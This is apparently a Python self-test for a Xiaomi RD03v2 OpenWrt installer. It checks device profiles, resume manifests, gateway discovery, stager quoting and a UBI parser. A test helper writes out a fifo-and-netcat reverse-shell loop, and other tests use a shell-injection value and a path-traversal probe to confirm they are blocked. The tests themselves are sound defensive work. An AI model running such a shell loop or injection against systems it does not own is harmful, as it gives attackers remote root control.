#!/usr/bin/env python3
"""Self-test for everything that does not need the router.

The parts worth testing off-hardware are the ones that would waste the
one-shot if they were wrong: the command channel's framing, the bulk
transfer, and the UBI parser that turns a raw dump into "is there a spare
kernel volume".  The channel test drives a real BusyBox `ash` over a real
socket using exactly the fifo+nc pattern the stager uses on the device, so a
framing bug shows up here rather than in the middle of a live run.

    python3 selftest.py
"""

import base64
import hashlib
import hmac
import http.server
import io
import itertools
import json
import os
import shutil
import socket
import socketserver
import struct
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import urllib.parse
from unittest import mock

import chain
import channel
import devices
import i18n
import release
import install
import probe
import restore
import ubiparse

# Assertions below are on the English text, whatever this machine's language.
os.environ["XIAOMI_INSTALL_LANG"] = "en"

REPO_ROOT = os.path.dirname(os.path.abspath(__file__))
NAND_SUPPORT_FIXTURE = os.path.join(
    REPO_ROOT, "testdata", "nand-support-v1.7.txt")

PASS, FAIL, SKIP = [], [], []


def check(name, cond, detail=""):
    (PASS if cond else FAIL).append(name)
    print(f"  [{'ok' if cond else 'FAIL'}] {name}{(' -- ' + detail) if detail else ''}")


def skip(name, detail=""):
    SKIP.append(name)
    print(f"  [skip] {name}{(' -- ' + detail) if detail else ''}")


def test_profiles():
    print("\n== device profiles ==")
    profile = devices.get_profile("rd03v2")
    check("RD03v2 is the only enabled profile",
          tuple(devices.PROFILES) == ("rd03v2",))
    good = {"hardware": "RD03v2", "model": "xiaomi.router.rd03v2",
            "romversion": "2.0.28"}
    check("validated stock identity accepted",
          devices.stock_identity_error(profile, good) is None)
    check("second validated stock ROM accepted",
          devices.stock_identity_error(
              profile, {**good, "romversion": "2.0.12"}) is None)
    check("issue #11: stock 2.0.31 is accepted for install",
          devices.stock_identity_error(
              profile, {**good, "romversion": "2.0.31"}) is None)
    check("wrong hardware rejected",
          "does not match" in devices.stock_identity_error(
              profile, {**good, "hardware": "RD23"}))
    check("untested stock ROM rejected",
          "not validated" in devices.stock_identity_error(
              profile, {**good, "romversion": "2.0.99"}))


def test_simple_installer_cli():
    import install
    print("\n== simple installer CLI ==")
    args = install.parse_args([])
    check("default command selects the latest standard release",
          args.image == "standard" and args.flavour == "default"
          and args.tag == devices.RD03V2.default_release == "latest"
          and args.stage == "all"
          and args.transport == "auto")
    args = install.parse_args(["nss", "--interface", "enx0", "--dry-run"])
    check("NSS selection maps to the NSS release family",
          args.image == "nss" and args.flavour == "nss")
    check("simple interface and dry-run options parse",
          args.discover == "enx0" and args.dry_run)
    args = install.parse_args(["--flavour", "nss", "--stage", "preflight"])
    check("advanced recovery arguments remain compatible",
          args.image == "nss" and args.stage == "preflight")

    root = tempfile.mkdtemp(prefix="xiaomi-transport-")
    try:
        os.makedirs(os.path.join(root, "eth0"))
        os.makedirs(os.path.join(root, "wlan0", "wireless"))
        check("wired interface detection",
              install.detect_transport("eth0", root) == "wired")
        check("Wi-Fi interface detection",
              install.detect_transport("wlan0", root) == "wifi")
    finally:
        shutil.rmtree(root, ignore_errors=True)


def test_firstboot_configuration():
    import install
    print("\n== first-boot configuration ==")
    root = tempfile.mkdtemp(prefix="xiaomi-firstboot-")
    try:
        archive = os.path.join(root, "root-only.tar.gz")
        install.build_config_tar(
            archive, "", "", devices.RD03V2, pwhash="$6$testhash")
        with tarfile.open(archive) as tf:
            member = tf.getmembers()[0]
            body = tf.extractfile(member).read().decode()
        check("root-password-only archive leaves wireless untouched",
              "wireless." not in body and "/etc/shadow" in body)

        archive = os.path.join(root, "wifi.tar.gz")
        install.build_config_tar(
            archive, "ExampleNetwork", "ExamplePass123", devices.RD03V2,
            country="BR")
        with tarfile.open(archive) as tf:
            body = tf.extractfile(tf.getmembers()[0]).read().decode()
        check("Wi-Fi archive enables only explicit valid configuration",
              "ssid='ExampleNetwork'" in body and "key='ExamplePass123'" in body
              and "country='BR'" in body)

        rejected = 0
        for values in (("x" * 33, "12345678", "BR"),
                       ("ok", "short", "BR"),
                       ("ok", "pässword", "BR"),
                       ("ok", "12345678", "")):
            try:
                install.validate_firstboot_config(*values)
            except install.Abort:
                rejected += 1
        check("invalid Wi-Fi values fail before flashing", rejected == 4,
              str(rejected))
    finally:
        shutil.rmtree(root, ignore_errors=True)


def test_restore_guards():
    import restore
    print("\n== restore trust and boot environment ==")
    digest = "a" * 64
    try:
        restore.require_trusted_image(digest, None)
        check("unknown stock image fails closed", False)
    except restore.RestoreError:
        check("unknown stock image fails closed", True)
    restore.require_trusted_image(digest, None, digest)
    check("exact explicit development digest is accepted", True)
    parsed = restore.parse_env_values(
        "flag_last_success=0\nflag_boot_rootfs=0\n",
        ("flag_last_success", "flag_boot_rootfs"))
    check("boot environment parser requires exact keys",
          parsed == {"flag_last_success": "0", "flag_boot_rootfs": "0"})
    try:
        restore.parse_env_values("flag_last_success=0\n",
                                 ("flag_last_success", "flag_boot_rootfs"))
        check("missing boot environment value is refused", False)
    except restore.RestoreError:
        check("missing boot environment value is refused", True)

    original_ssh = restore.ssh
    writes = {}
    def fake_ssh(_host, command, timeout=180, check=True):
        if command.startswith("fw_setenv "):
            _cmd, key, value = command.split()
            writes[key] = value
            return 0, ""
        if command.startswith("fw_printenv "):
            return 0, "\n".join(f"{key}={writes[key]}" for key in command.split()[1:])
        return 1, "unexpected"
    try:
        restore.ssh = fake_ssh
        wanted = {"flag_last_success": 0, "flag_boot_rootfs": 0,
                  "flag_try_sys1_failed": 0, "flag_try_sys2_failed": 0,
                  "flag_boot_success": 1, "flag_ota_reboot": 0}
        got = restore.set_bootenv_verified("router", wanted)
        check("all boot-critical flags are written and verified exactly",
              got == {key: str(value) for key, value in wanted.items()})
    finally:
        restore.ssh = original_ssh


def test_resume_manifest_and_flash_guards():
    import install
    print("\n== resume manifest and permanent flash guards ==")
    root = tempfile.mkdtemp(prefix="xiaomi-resume-")
    try:
        image = os.path.join(root, "image.bin")
        open(image, "wb").write(b"image")
        args = install.parse_args(["nss", "--transport", "wired"])
        args.images = root
        args.discover = "eth0"
        args.root_password = "secret-not-persisted"
        rel = release.Release({"tag_name": "v1.11", "assets": []})
        images = {"sysupgrade": {"name": "image.bin", "path": image,
                                  "sha256": hashlib.sha256(b"image").hexdigest()}}
        path = os.path.join(root, "resume.json")
        data = install.write_resume_manifest(
            path, args, devices.RD03V2, rel, images, "token", None)
        check("resume manifest is private", (os.stat(path).st_mode & 0o777) == 0o600)
        check("resume manifest records the prepared phase",
              data["phase"] == "prepared")
        check("latest selection records a concrete release and image hashes",
              args.tag == "latest" and data["release"] == "v1.11"
              and data["images"]["sysupgrade"]["sha256"]
              == images["sysupgrade"]["sha256"])
        check("resume records password requirement without plaintext",
              data["root_password_set"] is True
              and "secret-not-persisted" not in open(path).read())
        check("resume starts without a root-shell marker",
              data["root_shell_up"] is False)
        install.record_root_shell(path)
        check("the root shell is recorded once it is up",
              install.load_resume_manifest(path)["root_shell_up"] is True)
        advanced = install.update_resume_phase(path, "preflight-complete")
        check("resume phase update is atomic and persistent",
              advanced["phase"] == "preflight-complete"
              and install.load_resume_manifest(path)["phase"] == "preflight-complete"
              and advanced["root_shell_up"] is True)
        install.verify_resume_selection(
            data, args, devices.RD03V2, rel, images)
        check("matching resume selection is accepted", True)
        bad = dict(data)
        bad["flavour"] = "default"
        try:
            install.verify_resume_selection(
                bad, args, devices.RD03V2, rel, images)
            check("resume flavor drift is refused", False)
        except install.Abort:
            check("resume flavor drift is refused", True)

        changed = {"sysupgrade": {**images["sysupgrade"], "sha256": "0" * 64}}
        try:
            install.verify_resume_selection(
                data, args, devices.RD03V2, rel, changed)
            check("resume image hash drift is refused", False)
        except install.Abort:
            check("resume image hash drift is refused", True)

        v16 = release.Release({"tag_name": "v1.6", "assets": []})
        try:
            install.require_permanent_nand_support(
                "be", v16, devices.RD03V2, root)
            check("direct flash applies permanent NAND gate", False)
        except install.Abort:
            check("direct flash applies permanent NAND gate", True)

        mtd = ("mtd18: 02400000 00020000 \"ubi_kernel\"\n"
               "mtd19: 05180000 00020000 \"rootfs\"\n")
        check("permanent success requires overlay",
              install.permanent_system_matches(
                  devices.RD03V2, devices.RD03V2.openwrt_board, "overlay", mtd)
              and not install.permanent_system_matches(
                  devices.RD03V2, devices.RD03V2.openwrt_board, "tmpfs", mtd))
        launcher = install.build_sysupgrade_launcher("")
        check("sysupgrade waits for operator acknowledgement before execution",
              "xiaomi-sysupgrade.ack" in launcher
              and launcher.index("xiaomi-sysupgrade.ack")
              < launcher.index("exec /sbin/sysupgrade"))
        with mock.patch("socket.gethostbyname", return_value="127.0.0.42"):
            check("hostname peers normalize to numeric addresses",
                  channel.normalize_peer("router.test") == "127.0.0.42")
    finally:
        shutil.rmtree(root, ignore_errors=True)


def test_rediscovery():
    import install
    print("\n== post-pivot rediscovery ==")
    fallback = devices.RD03V2.openwrt_host

    # Issue #4: the RAM system's DHCP made it the host's gateway, and the
    # link-local failure was swallowed -- the timeout said neither.
    with mock.patch.object(install, "default_routes",
                           return_value=[(fallback, "eth0")]), \
            mock.patch.object(install, "discover_linklocal",
                              side_effect=install.Abort(
                                  "cannot probe eth0: no ping6")), \
            mock.patch.object(install.time, "sleep"):
        try:
            install.wait_and_discover("eth0", deadline_s=0.2, fallback=fallback)
            check("rediscovery timeout explains itself", False, "no Abort")
        except install.Abort as e:
            msg = str(e)
            check("rediscovery timeout names the skipped gateway fallback",
                  f"{fallback} skipped: it is this host's default gateway "
                  "(via eth0)" in msg, msg)
            check("rediscovery timeout keeps the link-local failure",
                  "link-local: cannot probe eth0: no ping6" in msg, msg)

    with mock.patch.object(install, "default_routes", return_value=[]), \
            mock.patch.object(install.chain, "local_interface",
                              return_value="wlan0"), \
            mock.patch.object(install, "discover_linklocal",
                              return_value="fe80::1%eth0"):
        check("rediscovery returns the link-local peer",
              install.wait_and_discover("eth0", deadline_s=5,
                                        fallback=fallback) == "fe80::1%eth0")

    # A resume manifest sets args.discover; an explicit host must still win.
    args = install.parse_args(["--transport", "wired"])
    args.discover = "eth0"
    args.openwrt_host = fallback
    with mock.patch.object(install, "wait_and_discover",
                           return_value="fe80::2%eth0") as wad:
        host = install.flash_stage_host(args, devices.RD03V2, "fe80::1%eth0")
    check("explicit --openwrt-host skips rediscovery on a resumed flash",
          host == "fe80::1%eth0" and not wad.called)
    with mock.patch.object(install, "wait_and_discover",
                           return_value="fe80::2%eth0") as wad:
        host = install.flash_stage_host(args, devices.RD03V2, None)
    check("resumed flash still rediscovers without an explicit host",
          host == "fe80::2%eth0"
          and wad.call_args == mock.call("eth0", fallback=fallback,
                                         router_gateway_ok=True))


def test_router_gateway():
    import install
    import restore
    print("\n== router as this host's gateway (issue #4) ==")
    fallback = devices.RD03V2.openwrt_host
    dropbear = ("SSH-2.0-dropbear_2024.86", None)
    mac, other_mac = "aa:aa:aa:aa:aa:aa", "bb:bb:bb:bb:bb:bb"

    # ping6 is gone on some distributions; ping -6 does the same probe.
    def fake_run_for(cmds):
        def fake_run(cmd, **_kw):
            cmds.append(cmd)
            if cmd[0] == "ip":
                return mock.Mock(stdout="2: eth0    inet6 fe80::aaaa/64 "
                                        "scope link\n", stderr="")
            return mock.Mock(stdout="64 bytes from fe80::aaaa%eth0: icmp_seq=1\n"
                                    "64 bytes from fe80::2%eth0: icmp_seq=1 "
                                    "(DUP!)\n", stderr="")
        return fake_run
    for which, first in ((None, ["ping", "-6"]), ("/usr/bin/ping6", ["ping6"])):
        cmds = []
        with mock.patch.object(install.subprocess, "run",
                               side_effect=fake_run_for(cmds)), \
                mock.patch.object(install.shutil, "which", return_value=which), \
                mock.patch.object(install, "ssh_banner", return_value=dropbear):
            found = install.discover_linklocal("eth0")
        pings = [c for c in cmds if c[0] != "ip"]
        check(f"link-local probe runs {' '.join(first)} "
              f"({'ping6 present' if which else 'no ping6'})",
              found == "fe80::2%eth0" and pings
              and pings[0][:len(first)] == first, f"{found} {pings}")

    routes = [("192.168.4.1", "wlp4s0"), (fallback, "eth0")]
    with mock.patch.object(install, "default_routes", return_value=routes), \
            mock.patch.object(install.chain, "local_interface",
                              return_value="eth0"), \
            mock.patch.object(install, "ssh_banner", return_value=dropbear), \
            mock.patch.object(install, "discover_linklocal",
                              side_effect=install.Abort("none")), \
            mock.patch.object(install.time, "sleep"):
        check("the reporter's routes: the router's gateway on the cable is "
              "found when the caller opts in",
              install.wait_and_discover("eth0", deadline_s=5, fallback=fallback,
                                        router_gateway_ok=True) == fallback)
        try:
            install.wait_and_discover("eth0", deadline_s=0.2, fallback=fallback)
            check("without the opt-in the gateway is still skipped", False)
        except install.Abort as e:
            check("without the opt-in the gateway is still skipped",
                  "skipped: it is this host's default gateway (via eth0)"
                  in str(e), str(e))
        with mock.patch.object(install, "neighbour_mac",
                               return_value=other_mac):
            try:
                install.wait_and_discover("eth0", deadline_s=0.2,
                                          fallback=fallback,
                                          router_gateway_ok=True,
                                          router_mac=mac)
                check("a gateway answering from another MAC is not taken",
                      False)
            except install.Abort as e:
                check("a gateway answering from another MAC is not taken",
                      f"answers from MAC {other_mac}" in str(e), str(e))
        with mock.patch.object(install, "neighbour_mac", return_value=mac):
            check("a gateway answering from the recorded MAC is taken",
                  install.wait_and_discover(
                      "eth0", deadline_s=5, fallback=fallback,
                      router_gateway_ok=True, router_mac=mac) == fallback)

    both = [(fallback, "wlan0"), (fallback, "eth0")]
    with mock.patch.object(install, "default_routes", return_value=both), \
            mock.patch.object(install.chain, "local_interface",
                              return_value="eth0"):
        check("192.168.1.1 as gateway on another interface too is refused",
              install.gateway_conflict(fallback, "eth0")
              == "it is this host's default gateway (via wlan0)")
    with mock.patch.object(install, "default_routes",
                           return_value=[(fallback, "eth0")]), \
            mock.patch.object(install.chain, "local_interface",
                              return_value="wlan0"):
        check("a cable gateway this host reaches elsewhere is refused",
              "reaches it via wlan0" in
              (install.gateway_conflict(fallback, "eth0") or ""))

    with mock.patch.object(install, "default_routes",
                           return_value=[(fallback, "eth0")]), \
            mock.patch.object(install.chain, "local_interface",
                              return_value="eth0"), \
            mock.patch.object(install, "ssh_banner", return_value=dropbear), \
            mock.patch.object(install, "neighbour_mac", return_value=mac):
        def refused(**kw):
            try:
                install.check_is_openwrt_ram(fallback, **kw)
                return False
            except install.Abort:
                return True
        check("identity check: gateway refused without router_iface",
              refused())
        check("identity check: gateway accepted on the router cable",
              not refused(router_iface="eth0"))
        check("identity check: gateway accepted with the recorded MAC",
              not refused(router_iface="eth0", router_mac=mac))
        check("identity check: gateway refused from another MAC",
              refused(router_iface="eth0", router_mac=other_mac))
        check("identity check: a link-local is not a gateway",
              install.check_is_openwrt_ram("fe80::1%eth0") == dropbear[0])

    # The RAM stage offers only the empty password.
    tried = []

    def denied(cmd, **kwargs):
        # sshpass receives the secret through SSHPASS (`-e`), not argv.
        tried.append(kwargs.get("env", {}).get("SSHPASS",
                                               cmd[2] if len(cmd) > 2 else None))
        return mock.Mock(returncode=255, stdout="",
                         stderr="root@h: Permission denied (password).")
    with mock.patch.object(install.subprocess, "run", side_effect=denied), \
            mock.patch.object(install.shutil, "which",
                              return_value="/usr/bin/sshpass"), \
            mock.patch.object(install, "SSH_PASSWORDS", ["", "secret"]):
        install.ssh("h", "true", check=False, passwords=install.RAM_PASSWORDS)
        ram_tried = list(tried)
        tried.clear()
        install.ssh("h", "true", check=False)
    check("RAM-stage ssh offers only the empty password", ram_tried == [""],
          str(ram_tried))
    check("default ssh still tries the configured password",
          tried == ["", "secret"], str(tried))

    with mock.patch.object(install, "ssh_banner", return_value=dropbear), \
            mock.patch.object(install, "check_is_openwrt_ram") as chk, \
            mock.patch.object(install, "ssh",
                              return_value=(255, "Permission denied")), \
            mock.patch.object(install.time, "sleep"):
        try:
            install.wait_for_openwrt(fallback, deadline_s=5,
                                     router_iface="eth0",
                                     passwords=install.RAM_PASSWORDS)
            check("a box refusing the empty password is not the RAM system",
                  False)
        except install.Abort as e:
            check("a box refusing the empty password is not the RAM system",
                  "refused the empty root password" in str(e)
                  and chk.call_args == mock.call(fallback,
                                                 router_iface="eth0"), str(e))

    seen = []

    def fake_ssh(_host, cmd, timeout=120, check=True, passwords=None):
        seen.append(passwords)
        if "board_name" in cmd:
            return 0, devices.RD03V2.openwrt_board
        if "rootfs_type" in cmd:
            return 0, "tmpfs"
        if "/proc/mtd" in cmd:
            return 0, ('mtd18: 02400000 00020000 "ubi_kernel"\n'
                       'mtd19: 05180000 00020000 "rootfs"\n')
        if "/sys/class/mtd/mtd0/" in cmd:
            return 0, NAND_4BIT
        return 0, ""
    with mock.patch.object(install, "wait_for_openwrt",
                           return_value=True) as wfo, \
            mock.patch.object(install, "ssh", side_effect=fake_ssh), \
            mock.patch.object(install, "neighbour_mac", return_value=mac), \
            mock.patch.object(install, "update_resume_fields") as urf, \
            mock.patch.object(install, "require_permanent_nand_support",
                              side_effect=install.Abort("stop here")):
        try:
            install.flash(fallback, None, {}, True, devices.RD03V2, "images",
                          manifest_path="/x/resume.json", transport="wired",
                          verify_interface="eth0", router_iface="eth0")
        except install.Abort:
            pass
    check("flash identifies the RAM system on the router cable, empty "
          "password only",
          wfo.call_args == mock.call(fallback, router_iface="eth0",
                                     passwords=install.RAM_PASSWORDS))
    check("flash offers the RAM system only the empty password",
          seen and all(p == install.RAM_PASSWORDS for p in seen), str(seen))
    check("flash records the RAM system's MAC in the manifest",
          urf.call_args == mock.call("/x/resume.json", router_mac=mac))

    # Review finding #1: a MAC must still be checked once recorded, even in
    # the moment it is not *currently* read back as a default gateway (e.g. a
    # DHCP window with only a connected route so far).
    with mock.patch.object(install, "default_routes", return_value=[]), \
            mock.patch.object(install.chain, "local_interface",
                              return_value="eth0"), \
            mock.patch.object(install, "ssh_banner", return_value=dropbear), \
            mock.patch.object(install, "neighbour_mac",
                              return_value=other_mac), \
            mock.patch.object(install.time, "sleep"):
        try:
            install.wait_and_discover("eth0", deadline_s=0.2, fallback=fallback,
                                      router_gateway_ok=True, router_mac=mac)
            check("finding #1: discovery still checks the MAC outside the "
                  "gateway window", False)
        except install.Abort as e:
            check("finding #1: discovery still checks the MAC outside the "
                  "gateway window",
                  f"answers from MAC {other_mac}" in str(e), str(e))
    with mock.patch.object(install, "default_routes", return_value=[]), \
            mock.patch.object(install.chain, "local_interface",
                              return_value="eth0"), \
            mock.patch.object(install, "ssh_banner", return_value=dropbear), \
            mock.patch.object(install, "neighbour_mac",
                              return_value=other_mac):
        try:
            install.check_is_openwrt_ram(fallback, router_iface="eth0",
                                         router_mac=mac)
            check("finding #1: identity check still checks the MAC outside "
                  "the gateway window", False)
        except install.Abort as e:
            check("finding #1: identity check still checks the MAC outside "
                  "the gateway window",
                  f"answers from MAC {other_mac}" in str(e), str(e))

    # A link-local candidate is exempt: it already identifies the one device
    # on the link, so it is not bound to the RAM stage's recorded MAC.
    with mock.patch.object(install, "ssh_banner", return_value=dropbear), \
            mock.patch.object(install, "neighbour_mac") as nbr:
        result = install.check_is_openwrt_ram(
            "fe80::1%eth0", router_iface="eth0", router_mac=mac)
        check("a link-local candidate is not bound to the recorded MAC",
              result == dropbear[0] and not nbr.called)

    # Gap noted in review: the MAC can't always be read; flash() must not
    # crash, and must not teach the manifest a MAC it never confirmed.
    with mock.patch.object(install, "wait_for_openwrt", return_value=True), \
            mock.patch.object(install, "ssh", side_effect=fake_ssh), \
            mock.patch.object(install, "neighbour_mac", return_value=None), \
            mock.patch.object(install, "update_resume_fields") as urf_none, \
            mock.patch.object(install, "require_permanent_nand_support",
                              side_effect=install.Abort("stop here")):
        try:
            install.flash(fallback, None, {}, True, devices.RD03V2, "images",
                          manifest_path="/x/resume.json", transport="wired",
                          verify_interface="eth0", router_iface="eth0")
        except install.Abort:
            pass
    check("flash does not record a MAC it could not read", not urf_none.called)

    def verify_kwargs(passwords, router_mac):
        with mock.patch.object(install, "SSH_PASSWORDS", passwords), \
                mock.patch.object(install, "wait_and_discover",
                                  side_effect=install.Abort("none")) as wad, \
                mock.patch.object(install.time, "sleep"):
            try:
                install.verify_permanent_system(
                    devices.RD03V2, interface="eth0", fallback=fallback,
                    deadline_s=0.2, router_mac=router_mac)
            except install.Abort:
                pass
        kw = wad.call_args.kwargs
        return kw["router_gateway_ok"], kw["router_mac"]
    check("verification: password set, no recorded MAC -> gateway refused",
          verify_kwargs(["", "secret"], None) == (False, None))
    check("verification: password set, recorded MAC -> gateway bound to it",
          verify_kwargs(["", "secret"], mac) == (True, mac))
    check("verification: no password -> gateway accepted, no MAC needed",
          verify_kwargs([""], mac) == (True, None))

    with mock.patch.object(install, "detect_transport", return_value="wired"), \
            mock.patch.object(install, "wait_and_discover",
                              return_value=fallback) as wad, \
            mock.patch.object(install, "check_is_openwrt_ram") as chk:
        with mock.patch.object(restore, "SSH_PASSWORDS", [""]):
            host = restore.locate(None, "eth0", devices.RD03V2)
        check("restore finds the RAM system at 192.168.1.1 on a cable",
              host == fallback
              and wad.call_args.kwargs["fallback"] == fallback
              and wad.call_args.kwargs["router_gateway_ok"] is True
              and chk.call_args == mock.call(fallback, router_iface="eth0"))
        with mock.patch.object(restore, "SSH_PASSWORDS", ["", "secret"]):
            restore.locate(None, "eth0", devices.RD03V2)
        check("restore keeps refusing gateways once a password is involved",
              wad.call_args.kwargs["router_gateway_ok"] is False
              and chk.call_args == mock.call(fallback, router_iface=None))


def test_atomic_writer_scripts():
    import inspect
    import install
    import restore
    import revert
    print("\n== detached writer locks ==")
    scripts = (install.FLASH_SCRIPT, restore.RESTORE_SCRIPT, revert.PIVOT_SCRIPT)
    check("all detached writers use atomic mkdir locks",
          all("mkdir " in script and "/pid" in script for script in scripts))
    check("detached writers do not use check-then-touch locks",
          all("[ -e" not in script and ": >" not in script for script in scripts))
    pivot_source = inspect.getsource(install.pivot)
    check("install inspects writer state before staging remote inputs",
          pivot_source.index("prepare_flash_job")
          < pivot_source.index("perform_pivot_write"))


# ---- 1. stager rendering ----------------------------------------------------


def test_stager():
    print("\n== stager ==")
    cases = {
        "factory (open AP)": [],
        "wpa2 with a known key": [
            {"ifname": "wl0", "ssid": "MyNet", "encryption": "psk2",
             "password": "hunter22", "channel": "6"},
            {"ifname": "wl1", "ssid": "MyNet_5G", "encryption": "psk2",
             "password": "hunter22", "channel": "44"},
        ],
        "mixed / unknown": [
            {"ifname": "wl0", "ssid": "A", "encryption": "", "password": ""},
        ],
        # The captured values come back from the stock router over plain HTTP.
        # A legal WPA2 key may contain an apostrophe, and anything crafted must
        # not be able to close the quote and run a command as root.
        "wpa2 with an apostrophe": [
            {"ifname": "wl0", "ssid": "A", "encryption": "psk2",
             "password": "pa'ss", "channel": "6"},
        ],
        "wpa2 with spaces at the edges": [
            {"ifname": "wl0", "ssid": "A", "encryption": "psk2",
             "password": " spaced key ", "channel": "6"},
        ],
        "hostile encryption mode": [
            {"ifname": "wl0", "ssid": "A", "encryption": "psk2'; id #",
             "password": "x", "channel": "6"},
        ],
    }
    for label, restore in cases.items():
        blob = channel.build_stager(
            "192.0.2.2", 8000, 4444, restore, "testtoken")
        with tempfile.NamedTemporaryFile("wb", suffix=".sh", delete=False) as fh:
            fh.write(blob)
            path = fh.name
        for shell in (["busybox", "ash"], ["dash"]):
            if not shutil.which(shell[0]):
                continue
            r = subprocess.run(shell + ["-n", path], capture_output=True, text=True)
            check(f"{label}: {' '.join(shell)} -n", r.returncode == 0,
                  r.stderr.strip())
        os.unlink(path)

    wpa = channel.build_stager(
        "10.0.0.1", 8000, 4444, cases["wpa2 with a known key"], "testtoken")
    check("wpa2 case restores the captured cipher", b"encryption='psk2'" in wpa)

    quoted = channel.build_stager("192.0.2.2", 8000, 4444, [
        {"ifname": "wl0", "encryption": "psk2", "password": "pa'ss"}], "t")
    check("a key with an apostrophe is quoted, not left unterminated",
          b"'pa'\"'\"'ss'" in quoted, quoted.decode(errors="replace")[-400:])
    spaced = channel.build_stager("192.0.2.2", 8000, 4444, [
        {"ifname": "wl0", "encryption": "psk2", "password": " spaced key "}], "t")
    check("a key with meaningful spaces is not silently trimmed",
          b"' spaced key '" in spaced, spaced.decode(errors="replace")[-400:])
    check("wpa2 case restores the captured key", b"key='hunter22'" in wpa)
    hint = channel.expected_wifi([{"encryption": "psk2", "password": " spaced key "}])
    check("the reconnect hint does not trim a key's spaces",
          hint[0][2].endswith("key= spaced key "), str(hint))
    open_ = channel.build_stager(
        "10.0.0.1", 8000, 4444, [], "testtoken")
    check("unknown radio config falls back to an open AP",
          b"encryption='none'" in open_ and b"delete wireless.$s.key" in open_)

    exp = channel.expected_wifi(cases["wpa2 with a known key"])
    check("reconnect hint names ssid and key",
          exp[0][1] == "MyNet" and "hunter22" in exp[0][2], str(exp))


# ---- 2. command channel + bulk transfer -------------------------------------


def _fake_device(shell_port, workdir, token):
    """The device half of the stager's channel loop, verbatim in shape."""
    script = (
        f"cd {workdir}; "
        "while true; do "
        "  rm -f ch; mkfifo ch 2>/dev/null; "
        f"  {{ printf 'AUTH %s\\n' {token}; /bin/sh < ch 2>&1; }} "
        f"| busybox nc 127.0.0.1 {shell_port} > ch; "
        "  sleep 1; "
        "done"
    )
    return subprocess.Popen(["busybox", "sh", "-c", script],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                            start_new_session=True)


def test_channel():
    print("\n== command channel ==")
    if not shutil.which("busybox"):
        skip("command channel", "BusyBox is not installed")
        return
    def free_port():
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as probe_socket:
            probe_socket.bind(("127.0.0.1", 0))
            return probe_socket.getsockname()[1]

    sport = free_port()
    fport = free_port()
    while fport == sport:
        fport = free_port()
    workdir = tempfile.mkdtemp(prefix="rd03v2-selftest-")
    outdir = os.path.join(workdir, "out")
    os.makedirs(outdir)

    token = "selftesttoken"
    payload_size = 3 * 1024 * 1024
    ch = channel.ShellChannel("127.0.0.1", sport, token, "127.0.0.1")
    sink = channel.FileSink(
        "127.0.0.1", fport, outdir, token, "127.0.0.1",
        {"blob.bin": payload_size})
    dev = _fake_device(sport, workdir, token)
    try:
        check("device dialled in", ch.wait(timeout=20))
        if not ch.connected.is_set():
            return

        rc, out = ch.run("echo hello", quiet=True)
        check("simple command", rc == 0 and out == "hello", f"rc={rc} out={out!r}")

        with socket.create_connection(("127.0.0.1", sport), timeout=5) as rogue:
            rogue.sendall(b"AUTH wrong-token\n")
        time.sleep(0.1)
        rc, out = ch.run("echo authentic", quiet=True)
        check("unauthenticated shell cannot replace router channel",
              rc == 0 and out == "authentic")

        escaped = os.path.join(workdir, "escaped.txt")
        with socket.create_connection(("127.0.0.1", fport), timeout=5) as rogue:
            rogue.sendall(
                f"AUTH {token}\nFILE ../escaped.txt 1\nX".encode())
        time.sleep(0.1)
        check("file sink rejects traversal outside output directory",
              not os.path.exists(escaped))

        # in a subshell: `exit 7` on the channel shell itself would end the
        # session, which is exactly what the reconnect loop is for but not
        # what we are measuring here
        rc, out = ch.run("(exit 7)", quiet=True)
        check("exit code is carried back", rc == 7, f"rc={rc}")

        rc, out = ch.run("false", quiet=True)
        check("failing builtin reports rc=1", rc == 1, f"rc={rc}")

        rc, out = ch.run("ls /definitely-not-here 2>&1", quiet=True)
        check("stderr is captured", rc != 0 and "not" in out.lower(), out[:60])

        big = ch.run("i=0; while [ $i -lt 400 ]; do echo line-$i; i=$((i+1)); done",
                     quiet=True)[1]
        check("multi-KB output reassembles", big.count("\n") == 399
              and big.endswith("line-399"), f"{len(big)} B")

        rc, out = ch.run("printf 'a\\tb\\nc__MARK__d\\n'", quiet=True)
        check("payload that looks like a marker is not eaten",
              "c__MARK__d" in out, out[:60])

        # a fresh connection replaces the old one, as after a Wi-Fi bounce
        with ch.lock:
            ch.sock.close()
            ch.sock = None
            ch.connected.clear()
        rc, out = ch.run("echo back", timeout=60, quiet=True)
        check("survives a reconnect", rc == 0 and out == "back", f"rc={rc} out={out!r}")

        # bulk transfer, the same shape probe.pull() uses
        payload = os.urandom(payload_size)
        src = os.path.join(workdir, "blob.bin")
        with open(src, "wb") as fh:
            fh.write(payload)
        cmd = (f'({{ echo "AUTH {token}"; echo "FILE blob.bin {len(payload)}"; '
               f'dd if={src} bs=65536 2>/dev/null; }} '
               f'| busybox nc 127.0.0.1 {fport}) >/dev/null 2>&1 &')
        ch.run(cmd, retries=0, quiet=True)
        name, path, got, want = sink.wait(timeout=60)
        ok = path is not None and got == want == len(payload)
        check("3 MB bulk transfer", ok, f"{got}/{want}")
        if ok:
            check("bulk transfer is byte-exact",
                  hashlib.sha256(open(path, "rb").read()).digest()
                  == hashlib.sha256(payload).digest())
    finally:
        try:
            os.killpg(os.getpgid(dev.pid), 15)
        except Exception:                                        # noqa: BLE001
            dev.kill()
        shutil.rmtree(workdir, ignore_errors=True)


# ---- 3. UBI parser ----------------------------------------------------------


def _mk_ubi(peb_size=131072, vid_off=2048, data_off=4096, volumes=None,
            stale=None, image_seq=0x5A5A5A5A):
    """Synthesise a UBI image shaped like a stock kernel partition.

    volumes: list of (vol_id, name, vol_type, payload)
    """
    volumes = volumes or []
    leb = peb_size - data_off
    pebs = []

    def ec_hdr():
        h = bytearray(64)
        h[0:4] = ubiparse.EC_MAGIC
        h[4] = 1
        h[8:16] = struct.pack(">Q", 12)
        h[16:20] = struct.pack(">I", vid_off)
        h[20:24] = struct.pack(">I", data_off)
        h[24:28] = struct.pack(">I", image_seq)
        return h

    def vid_hdr(vol_id, lnum, vol_type, data_size, used_ebs, sqnum=100):
        h = bytearray(64)
        h[0:4] = ubiparse.VID_MAGIC
        h[4] = 1
        h[5] = vol_type
        h[8:12] = struct.pack(">I", vol_id)
        h[12:16] = struct.pack(">I", lnum)
        h[20:24] = struct.pack(">I", data_size)
        h[24:28] = struct.pack(">I", used_ebs)
        h[0x28:0x30] = struct.pack(">Q", sqnum)
        return h

    def peb(vid, payload):
